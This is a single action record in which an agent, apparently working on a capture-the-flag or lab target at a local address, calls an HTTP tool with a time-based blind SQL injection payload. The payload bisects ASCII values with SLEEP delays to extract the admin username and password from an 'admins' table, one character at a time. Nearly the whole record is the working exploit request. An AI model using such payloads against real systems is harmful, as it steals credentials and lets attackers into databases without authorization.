# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 二分法提取第2字符ASCII值(已确认>96)

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则ASCII\u003e108, 否则\u003c=108","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),2,1))\u003e108,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"二分法提取第2字符ASCII值(已确认\u003e96)","identifier":"sqli_time_blind_char2_narrow","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

